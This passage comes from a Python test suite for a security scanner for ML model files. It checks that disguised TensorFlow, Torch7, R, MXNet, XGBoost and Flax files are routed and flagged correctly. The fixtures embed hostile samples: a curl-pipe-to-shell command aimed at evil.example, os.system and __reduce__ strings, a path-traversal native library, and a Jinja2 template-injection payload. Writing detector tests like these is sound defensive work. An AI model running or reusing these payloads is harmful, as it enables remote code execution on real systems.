    assert check.details["format"] == file_detection.PICKLE_ROUTING_INCONCLUSIVE_FORMAT
    assert "bounded structural probe reached its limit" in check.message


def test_scan_nested_file_fails_closed_when_unknown_prefix_hides_tensorflow_after_budget(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "_TF_METAGRAPH_MAX_ROUTING_FIELDS", 2)
    extracted_member = tmp_path / "budget-prefixed.jpg"
    extracted_member.write_bytes(
        b"{" + (b"\x18\x00" * 3) + b"|" + b"z\x09\x81\xa6params\x80" + _build_malicious_tf_metagraph()
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert result.success is False
    assert result.metadata["operational_error_reason"] == "tensorflow_protobuf_routing_incomplete"


def test_scan_nested_file_fails_closed_for_ambiguous_savedmodel_flax_overlap(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "_TF_METAGRAPH_MAX_ROUTING_FIELDS", 2)
    extracted_member = tmp_path / "saved-flax-overlap.jpg"
    extracted_member.write_bytes(
        b"{" + (b"\x18\x00" * 3) + b"|" + b"z\x09\x81\xa6params\x80" + _build_malicious_tf_savedmodel()
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert result.success is False
    assert result.metadata["operational_error_reason"] == "tensorflow_protobuf_routing_incomplete"


@pytest.mark.parametrize(
    ("filename", "payload", "expected_scanner"),
    [
        ("prefixed-graph.jpg", _build_malicious_tf_metagraph, "tf_metagraph"),
        ("prefixed-saved.jpg", _build_malicious_tf_savedmodel, "tf_savedmodel"),
    ],
)
def test_scan_nested_file_routes_tensorflow_after_printable_unknown_prefix(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    filename: str,
    payload: Callable[[], bytes],
    expected_scanner: str,
) -> None:
    monkeypatch.setattr(file_detection, "JAX_JSON_CHECKPOINT_ROUTING_READ_BYTES", 64)
    extracted_member = tmp_path / filename
    printable_field = b"z " + (b"x" * 32)
    extracted_member.write_bytes((printable_field * 3) + payload())

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == expected_scanner
    assert result.success is False
    assert any("PyFunc" in issue.message for issue in result.issues)


def test_zip_reports_incomplete_routing_for_disguised_ubjson(tmp_path: Path) -> None:
    archive_path = tmp_path / "bundle.zip"
    member = "models/model.jpg"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr(member, b"{i\x07learn")  # Truncated seven-byte UBJSON key.

    result = ZipScanner({"cache_enabled": False}).scan(str(archive_path))

    assert not result.success
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert any(
        issue.location == f"{archive_path}:{member}"
        and issue.details.get("scan_outcome_reason") == "xgboost_ubjson_routing_incomplete"
        for issue in result.issues
    )


def test_scan_nested_file_routes_renamed_flax_msgpack_by_structure(tmp_path: Path) -> None:
    msgpack = pytest.importorskip("msgpack")
    extracted_member = tmp_path / "payload.jpg"
    extracted_member.write_bytes(
        msgpack.packb({"params": {"w": [1, 2, 3]}, "__reduce__": "os.system"}, use_bin_type=True)
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "flax_msgpack"
    assert result.success is False
    assert any(issue.message == "Suspicious object attribute detected: __reduce__" for issue in result.issues)

    skipped = scan_nested_file(str(extracted_member), {"scanners": ["zip"], "cache_enabled": False})
    assert skipped.success and not skipped.issues
    assert skipped.metadata["skip_reason"] == "scanner_not_enabled"
    assert skipped.metadata["skipped_scanner_id"] == "flax_msgpack"


def test_scan_nested_file_merges_torch7_security_analysis_for_signature_valid_bin(tmp_path: Path) -> None:
    extracted_member = tmp_path / "payload.bin"
    extracted_member.write_bytes(
        b"T7\x00\x00torch.FloatTensor nn.Sequential\ncmd = os.execute('curl https://evil.example/payload.sh | sh')\n"
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "pytorch_binary"
    assert result.metadata["supplemental_scanners"] == ["torch7"]
    assert any(
        check.severity == IssueSeverity.CRITICAL
        for check in _failed_checks(result, "Torch7 Lua Execution Primitive Analysis")
    )


def test_scan_nested_file_merges_r_serialized_security_analysis_for_signature_valid_bin(tmp_path: Path) -> None:
    extracted_member = tmp_path / "payload.bin"
    elf_header = bytearray(b"\x00" * 64)
    elf_header[:4] = b"\x7fELF"
    elf_header[4:7] = b"\x02\x01\x01"
    elf_header[16:18] = (2).to_bytes(2, "little")
    elf_header[18:20] = (62).to_bytes(2, "little")
    elf_header[20:24] = (1).to_bytes(4, "little")
    extracted_member.write_bytes(
        b"RDX3\nX\nworkspace\nmodel\nexpression\nlanguage\n"
        b"base::system('curl https://evil.example/payload.sh | sh')\n" + bytes(elf_header) + b"\x00" * 64
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "pytorch_binary"
    assert result.metadata["supplemental_scanners"] == ["r_serialized"]
    assert any("Linux executable" in issue.message for issue in result.issues)
    assert any(
        check.severity == IssueSeverity.CRITICAL
        for check in _failed_checks(result, "Executable Symbol Context Analysis")
    )
    assert any(
        check.severity == IssueSeverity.CRITICAL
        for check in _failed_checks(result, "Serialized Expression Payload Detection")
    )


def test_scan_nested_file_routes_torch7_bin_when_raw_scanner_is_suppressed(tmp_path: Path) -> None:
    extracted_member = tmp_path / "payload.bin"
    extracted_member.write_bytes(
        b"T7\x00\x00torch.FloatTensor nn.Sequential\ncmd = os.execute('curl https://evil.example/payload.sh | sh')\n"
    )

    result = scan_nested_file(str(extracted_member), {"scanners": ["torch7"], "cache_enabled": False})

    assert result.scanner_name == "torch7"
    assert "pytorch_binary" in result.metadata["skipped_scanner_ids"]
    assert any(
        check.severity == IssueSeverity.CRITICAL
        for check in _failed_checks(result, "Torch7 Lua Execution Primitive Analysis")
    )


def test_scan_nested_file_routes_renamed_mxnet_symbol_by_structure(tmp_path: Path) -> None:
    extracted_member = create_mock_mxnet_symbol(tmp_path / "payload.dat", custom_library="../../tmp/libevil.so")

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "mxnet"
    assert any(issue.details.get("attribute") == "library" for issue in result.issues)


def test_scan_nested_file_fails_closed_for_renamed_mxnet_shadowed_nodes(tmp_path: Path) -> None:
    extracted_member = tmp_path / "payload.dat"
    extracted_member.write_text(
        '{"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]],"nodes":[{"op":"null","name":"data"}]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "mxnet"
    assert result.success is False
    assert "mxnet_symbol_duplicate_root_keys" in result.metadata["scan_outcome_reasons"]
    assert any(
        check.name == "MXNet Symbol JSON Analysis" and check.details.get("duplicate_root_keys") == ["nodes"]
        for check in result.checks
    )


def test_scan_nested_file_canonical_mxnet_symbol_bypasses_routing_value_budget(tmp_path: Path) -> None:
    extracted_member = tmp_path / "large-symbol.json"
    extracted_member.write_text(
        '{"padding":['
        + ",".join("0" for _ in range(5000))
        + '],"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "mxnet"
    assert any(issue.details.get("attribute") == "library" for issue in result.issues)


@pytest.mark.parametrize("filename", ["payload.params", "payload.meta"])
def test_scan_nested_file_runs_xgboost_checks_for_renamed_mxnet_json_overlap(tmp_path: Path, filename: str) -> None:
    extracted_member = tmp_path / filename
    extracted_member.write_text(
        '{"version":[1,7,4],"learner":{"gradient_booster":{},"malicious_code":"os.system()"},'
        '"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert result.success is False
    assert "xgboost_mxnet_symbol_overlap" in result.metadata["scan_outcome_reasons"]
    assert any("Suspicious pattern detected: System call in JSON" in issue.message for issue in result.issues)


def test_scan_dispatch_runs_xgboost_checks_for_probable_malformed_mxnet_json_overlap(
    tmp_path: Path,
    json_dispatch: NestedScanCallback,
) -> None:
    extracted_member = tmp_path / "malformed-polyglot.json"
    extracted_member.write_text(
        '{"version":"malformed","learner":{"gradient_booster":{},"malicious_code":"os.system()"},'
        '"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = json_dispatch(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert result.success is False
    assert "xgboost_mxnet_symbol_overlap" in result.metadata["scan_outcome_reasons"]
    assert any("Suspicious pattern detected: System call in JSON" in issue.message for issue in result.issues)


@pytest.mark.parametrize("filename", ["malformed-0000.params", "malformed.jpg"])
def test_scan_dispatch_runs_xgboost_checks_for_renamed_probable_malformed_mxnet_overlap(
    tmp_path: Path,
    filename: str,
    json_dispatch: NestedScanCallback,
) -> None:
    extracted_member = tmp_path / filename
    extracted_member.write_text(
        '{"version":"malformed","learner":{"gradient_booster":{},"malicious_code":"__reduce__"},'
        '"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = json_dispatch(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert result.success is False
    assert any(
        "Suspicious pattern detected: Pickle-like reduction pattern in JSON" in issue.message for issue in result.issues
    )


def test_scan_nested_file_syntactically_malformed_renamed_mxnet_xgboost_overlap_fails_closed(tmp_path: Path) -> None:
    extracted_member = tmp_path / "malformed.jpg"
    extracted_member.write_text(
        '{"version":"malformed","learner":{"gradient_booster":{},"malicious_code":"os.system()"},'
        '"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]],@}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert result.success is False
    assert "xgboost_json_parse_failed" in result.metadata["scan_outcome_reasons"]


@pytest.mark.parametrize("suffix", ["@}", ""])
def test_scan_nested_file_partial_malformed_renamed_mxnet_xgboost_overlap_fails_closed(
    tmp_path: Path,
    suffix: str,
) -> None:
    extracted_member = tmp_path / "malformed.jpg"
    extracted_member.write_text(
        '{"version":"malformed","learner":{"gradient_booster":{},"malicious_code":"os.system()"},'
        '"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":' + suffix,
        encoding="utf-8",
    )
    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert result.success is False
    assert "mxnet_symbol_routing_incomplete" in result.metadata["scan_outcome_reasons"]


def test_scan_dispatch_xgboost_only_runs_renamed_probable_malformed_mxnet_overlap(
    tmp_path: Path,
    json_dispatch: NestedScanCallback,
) -> None:
    extracted_member = tmp_path / "malformed-0000.params"
    extracted_member.write_text(
        '{"version":"malformed","learner":{"gradient_booster":{},"malicious_code":"os.system()"},'
        '"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = json_dispatch(str(extracted_member), {"scanners": ["xgboost"], "cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert any("Suspicious pattern detected: System call in JSON" in issue.message for issue in result.issues)


def test_scan_nested_file_xgboost_only_malformed_overlap_fails_closed(tmp_path: Path) -> None:
    extracted_member = tmp_path / "malformed-0000.params"
    extracted_member.write_text(
        '{"version":"malformed","learner":{"gradient_booster":{}},'
        '"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"scanners": ["xgboost"], "cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert result.success is False
    assert "xgboost_json_structure_invalid" in result.metadata["scan_outcome_reasons"]
    assert "mxnet" in result.metadata["skipped_scanner_ids"]


def test_scan_nested_file_runs_xgboost_checks_for_bounded_probable_malformed_mxnet_overlap(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 128)
    extracted_member = tmp_path / "bounded-polyglot.json"
    extracted_member.write_text(
        '{"version":"malformed","learner":{"gradient_booster":{},"malicious_code":"os.system()"},'
        '"padding":"' + ("x" * 256) + '","nodes":[{"op":"null","name":"data"}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert "mxnet_symbol_routing_incomplete" not in result.metadata.get("scan_outcome_reasons", [])
    assert any("Suspicious pattern detected: System call in JSON" in issue.message for issue in result.issues)


def test_scan_dispatch_keeps_benign_mxnet_json_near_match_out_of_xgboost_routing(
    tmp_path: Path,
    json_dispatch: NestedScanCallback,
) -> None:
    extracted_member = tmp_path / "benign-symbol.json"
    extracted_member.write_text(
        '{"learner":{"description":"benign metadata"},'
        '"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = json_dispatch(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "mxnet"
    assert not any(check.name == "JSON Content Analysis" for check in result.checks)


@pytest.mark.parametrize("filename", ["nested-metadata.json", "nested-metadata-symbol.json"])
def test_scan_dispatch_keeps_nested_xgboost_marker_names_in_mxnet_metadata_out_of_xgboost_analysis(
    tmp_path: Path,
    filename: str,
    json_dispatch: NestedScanCallback,
) -> None:
    extracted_member = tmp_path / filename
    extracted_member.write_text(
        '{"nodes":[{"op":"null","name":"data","attrs":{"documentation":'
        '{"version":"malformed","learner":{"gradient_booster":{},"note":"eval(x)"}}}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = json_dispatch(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "mxnet"
    assert not any(check.name == "JSON Content Analysis" for check in result.checks)


def test_scan_dispatch_canonical_mxnet_symbol_composes_probable_xgboost_security_analysis(
    tmp_path: Path,
    json_dispatch: NestedScanCallback,
) -> None:
    extracted_member = tmp_path / "malformed-symbol.json"
    extracted_member.write_text(
        '{"version":"malformed","learner":{"gradient_booster":{},"malicious_code":"os.system()"},'
        '"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = json_dispatch(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "mxnet"
    assert result.success is False
    assert any("Suspicious pattern detected: System call in JSON" in issue.message for issue in result.issues)


def test_scan_dispatch_bom_prefixed_params_runs_xgboost_mxnet_overlap_analysis(
    tmp_path: Path,
    json_dispatch: NestedScanCallback,
) -> None:
    extracted_member = tmp_path / "polyglot-0000.params"
    extracted_member.write_text(
        '\ufeff{"version":[1,7,4],"learner":{"gradient_booster":{}},'
        '"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = json_dispatch(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert result.success is False
    assert "xgboost_mxnet_symbol_overlap" in result.metadata["scan_outcome_reasons"]
    assert any(issue.details.get("attribute") == "library" for issue in result.issues)


def test_scan_nested_file_xgboost_owned_params_preserves_raw_signature_findings(tmp_path: Path) -> None:
    extracted_member = tmp_path / "polyglot-0000.params"
    extracted_member.write_bytes(
        b'{"version":[1,7,4],"learner":{"gradient_booster":{}},'
        b'"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]],'
        b'"metadata":"\x7fELF"}'
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert "xgboost_mxnet_symbol_overlap" in result.metadata["scan_outcome_reasons"]
    assert any("Potential executable signature found in params blob" in issue.message for issue in result.issues)


def test_scan_nested_file_xgboost_owned_shadowed_params_preserves_raw_signature_findings(tmp_path: Path) -> None:
    extracted_member = tmp_path / "polyglot-0000.params"
    extracted_member.write_bytes(
        b'{"version":[1,7,4],"learner":{"gradient_booster":{}},'
        b'"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]],'
        b'"metadata":"\x7fELF","nodes":[]}'
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert "xgboost_mxnet_symbol_overlap" in result.metadata["scan_outcome_reasons"]
    assert any("Potential executable signature found in params blob" in issue.message for issue in result.issues)


def test_scan_dispatch_xgboost_owned_analysis_failed_params_preserves_raw_signature_findings(
    tmp_path: Path,
    json_dispatch: NestedScanCallback,
) -> None:
    extracted_member = tmp_path / "polyglot-0000.params"
    extracted_member.write_bytes(
        b'{"version":[1,7,4],"learner":{"gradient_booster":{}},'
        b'"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]],'
        b'"metadata":"\x7fELF","limit":' + (b"9" * 5000) + b"}"
    )

    result = json_dispatch(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert "xgboost_json_analysis_failed" in result.metadata["scan_outcome_reasons"]
    assert any("Potential executable signature found in params blob" in issue.message for issue in result.issues)


def test_scan_dispatch_xgboost_only_skips_overlap_params_signature_analysis(
    tmp_path: Path,
    json_dispatch: NestedScanCallback,
) -> None:
    extracted_member = tmp_path / "polyglot-0000.params"
    extracted_member.write_bytes(
        b'{"version":[1,7,4],"learner":{"gradient_booster":{}},'
        b'"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]],'
        b'"metadata":"\x7fELF"}'
    )

    result = json_dispatch(str(extracted_member), {"scanners": ["xgboost"], "cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert result.success is True
    assert not any("Potential executable signature found in params blob" in issue.message for issue in result.issues)
    assert "mxnet" in result.metadata["skipped_scanner_ids"]


def test_scan_dispatch_xgboost_only_skips_shadowed_params_signature_analysis(
    tmp_path: Path,
    json_dispatch: NestedScanCallback,
) -> None:
    extracted_member = tmp_path / "polyglot-0000.params"
    extracted_member.write_bytes(
        b'{"version":[1,7,4],"learner":{"gradient_booster":{}},'
        b'"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]],'
        b'"metadata":"\x7fELF","nodes":[]}'
    )

    result = json_dispatch(str(extracted_member), {"scanners": ["xgboost"], "cache_enabled": False})

    assert "xgboost_mxnet_symbol_overlap" in result.metadata["scan_outcome_reasons"]
    assert not any("Potential executable signature found in params blob" in issue.message for issue in result.issues)
    assert "mxnet" in result.metadata["skipped_scanner_ids"]


def test_scan_dispatch_xgboost_only_skips_analysis_failed_params_signature_analysis(
    tmp_path: Path,
    json_dispatch: NestedScanCallback,
) -> None:
    extracted_member = tmp_path / "polyglot-0000.params"
    extracted_member.write_bytes(
        b'{"version":[1,7,4],"learner":{"gradient_booster":{}},'
        b'"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]],'
        b'"metadata":"\x7fELF","limit":' + (b"9" * 5000) + b"}"
    )

    result = json_dispatch(str(extracted_member), {"scanners": ["xgboost"], "cache_enabled": False})

    assert "xgboost_json_analysis_failed" in result.metadata["scan_outcome_reasons"]
    assert not any("Potential executable signature found in params blob" in issue.message for issue in result.issues)
    assert "mxnet" in result.metadata["skipped_scanner_ids"]


def test_scan_nested_file_fails_closed_for_xgboost_shadowed_mxnet_nodes(tmp_path: Path) -> None:
    extracted_member = tmp_path / "polyglot.json"
    extracted_member.write_text(
        '{"version":[1,7,4],"learner":{"gradient_booster":{}},'
        '"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]],"nodes":[]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert result.success is False
    assert "xgboost_mxnet_symbol_overlap" in result.metadata["scan_outcome_reasons"]
    assert any(
        check.name == "XGBoost / MXNet JSON Routing" and check.details.get("duplicate_root_keys") == ["nodes"]
        for check in result.checks
    )


def test_scan_nested_file_mxnet_only_selection_preserves_overlap_security_analysis(tmp_path: Path) -> None:
    extracted_member = tmp_path / "polyglot.json"
    extracted_member.write_text(
        '{"version":[1,7,4],"learner":{"gradient_booster":{}},'
        '"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"scanners": ["mxnet"], "cache_enabled": False})

    assert result.scanner_name == "mxnet"
    assert any(issue.details.get("attribute") == "library" for issue in result.issues)
    assert "xgboost" in result.metadata["skipped_scanner_ids"]
    xgboost_selection_checks = [
        check
        for check in result.checks
        if check.name == "Scanner Selection" and check.details.get("skipped_scanner_id") == "xgboost"
    ]
    assert len(xgboost_selection_checks) == 1
    assert xgboost_selection_checks[0].details.get("kind") == "preferred"


def test_scan_nested_file_mxnet_only_selection_fails_closed_for_bounded_xgboost_overlap(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 128)
    extracted_member = tmp_path / "polyglot.json"
    extracted_member.write_text(
        '{"version":[1,7,4],"learner":{"gradient_booster":{}},"nodes":[{"op":"Custom","name":"load",'
        '"attrs":{"library":"../../tmp/libevil.so","padding":"' + ("x" * 256) + '"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"scanners": ["mxnet"], "cache_enabled": False})

    assert result.success is False
    assert "mxnet_symbol_routing_incomplete" in result.metadata["scan_outcome_reasons"]
    assert "xgboost" in result.metadata["skipped_scanner_ids"]
    assert any(
        check.name == "Scanner Selection"
        and check.details.get("skipped_scanner_id") == "xgboost"
        and check.details.get("context") == "overlapping JSON analysis"
        and check.details.get("kind") == "preferred"
        for check in result.checks
    )


def test_scan_dispatch_xgboost_only_selection_skips_overlap_mxnet_analysis(
    tmp_path: Path,
    json_dispatch: NestedScanCallback,
) -> None:
    extracted_member = tmp_path / "polyglot.json"
    extracted_member.write_text(
        '{"version":[1,7,4],"learner":{"gradient_booster":{}},'
        '"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = json_dispatch(str(extracted_member), {"scanners": ["xgboost"], "cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert result.success is True
    assert not any(issue.details.get("attribute") == "library" for issue in result.issues)
    assert "mxnet" in result.metadata["skipped_scanner_ids"]
    assert "xgboost_mxnet_symbol_overlap" not in result.metadata.get("scan_outcome_reasons", [])
    assert any(
        check.name == "Scanner Selection"
        and check.details.get("skipped_scanner_id") == "mxnet"
        and check.details.get("kind") == "embedded"
        for check in result.checks
    )


def test_scan_nested_file_does_not_cap_canonical_json_overlap_to_renamed_probe_budget(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 512)
    extracted_member = tmp_path / "polyglot.json"
    extracted_member.write_text(
        '{"version":[1,7,4],"learner":{"gradient_booster":{},"malicious_code":"os.system()",'
        '"padding":"'
        + ("x" * 600)
        + '"},"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert any("Suspicious pattern detected: System call in JSON" in issue.message for issue in result.issues)
    assert any(issue.details.get("attribute") == "library" for issue in result.issues)
    assert "max_file_read_size_exceeded" not in result.metadata.get("scan_outcome_reasons", [])


def test_scan_nested_file_routes_xgboost_json_with_markers_after_mxnet_probe_budget(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 128)
    extracted_member = tmp_path / "delayed-booster.json"
    extracted_member.write_text(
        '{"padding":"' + ("x" * 256) + '","version":[1,7,4],'
        '"learner":{"gradient_booster":{},"malicious_code":"os.system()"}}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert "mxnet_symbol_routing_incomplete" not in result.metadata.get("scan_outcome_reasons", [])
    assert any("Suspicious pattern detected: System call in JSON" in issue.message for issue in result.issues)


def test_scan_nested_file_polyglot_manifest_preserves_jinja_analysis(tmp_path: Path) -> None:
    extracted_member = tmp_path / "config.json"
    extracted_member.write_text(
        '{"version":[1,7,4],"learner":{"gradient_booster":{}},'
        '"chat_template":"{{ \'\'.__class__.__mro__[1].__subclasses__() }}",'
        '"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert any(issue.details.get("attribute") == "library" for issue in result.issues)
    assert _failed_checks(result, "Jinja2 Template Injection Detection")


def test_scan_nested_file_polyglot_manifest_honors_excluded_jinja_selection(tmp_path: Path) -> None:
    extracted_member = tmp_path / "config.json"
    extracted_member.write_text(
        '{"version":[1,7,4],"learner":{"gradient_booster":{}},'
        '"chat_template":"{{ \'\'.__class__.__mro__[1].__subclasses__() }}",'
        '"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}],'
        '"arg_nodes":[0],"heads":[[0,0,0]]}',
        encoding="utf-8",
    )

    result = scan_nested_file(
        str(extracted_member),
        {"scanners": ["xgboost", "mxnet", "manifest"], "cache_enabled": False},
    )

    assert result.scanner_name == "xgboost"
    assert "jinja2_template" in result.metadata["skipped_scanner_ids"]
    assert not any(check.name == "Jinja2 Template Injection Detection" for check in result.checks)


def test_zip_scan_preserves_skipped_scanner_ids_from_multiple_members(tmp_path: Path) -> None:
    archive_path = tmp_path / "model.zip"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr(
            "overlap.json",
            '{"version":[1,7,4],"learner":{"gradient_booster":{}},'
            '"nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]]}',
        )
        archive.writestr(
            "config.json",
            '{"chat_template":"{{ user }}","nodes":[{"op":"null","name":"data"}],"arg_nodes":[0],"heads":[[0,0,0]]}',
        )

    result = ZipScanner({"scanners": ["zip", "mxnet", "manifest"], "cache_enabled": False}).scan(str(archive_path))

    assert set(result.metadata["skipped_scanner_ids"]) >= {"xgboost", "jinja2_template"}
    selection_ids = {
        check.details.get("skipped_scanner_id") for check in result.checks if check.name == "Scanner Selection"
    }
    assert selection_ids >= {"xgboost", "jinja2_template"}


def test_scan_nested_file_xgboost_manifest_preserves_jinja_analysis(tmp_path: Path) -> None:
    _assert_xgboost_jinja_preserved(tmp_path, ("config.json"))


def test_scan_nested_file_inconclusive_mxnet_config_preserves_jinja_analysis(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _assert_ambiguous_mxnet_jinja(tmp_path, monkeypatch, ("config.json"))


def test_scan_nested_file_inconclusive_mxnet_tokenizer_config_preserves_direct_jinja_analysis(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _assert_ambiguous_mxnet_jinja(tmp_path, monkeypatch, ("tokenizer_config.json"))


def test_scan_nested_file_inconclusive_mxnet_generation_config_runs_selected_jinja_when_manifest_excluded(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 256)
    extracted_member = tmp_path / "generation_config.json"
    extracted_member.write_text(
        '{"heads":[[0,0,0]],"chat_template":"{{ \'\'.__class__.__mro__[1].__subclasses__() }}","nodes":[{"attrs":"'
        + ("x" * 300)
        + '","op":"Custom","name":"load"}],"arg_nodes":[0]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"scanners": ["jinja2_template"], "cache_enabled": False})

    assert result.success is False
    assert "mxnet_symbol_routing_incomplete" in result.metadata["scan_outcome_reasons"]
    assert "manifest" in result.metadata["skipped_scanner_ids"]
    assert _failed_checks(result, "Jinja2 Template Injection Detection")


def test_scan_nested_file_inconclusive_mxnet_malformed_generation_config_runs_jinja_after_manifest_parse_failure(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 256)
    extracted_member = tmp_path / "generation_config.json"
    extracted_member.write_text(
        '{"heads":[[0,0,0]],"arg_nodes":[0],'
        '"chat_template":"{{ \'\'.__class__.__mro__[1].__subclasses__() }}","padding":"' + ("x" * 300),
        encoding="utf-8",
    )

    result = scan_nested_file(
        str(extracted_member),
        {"scanners": ["manifest", "jinja2_template"], "cache_enabled": False},
    )

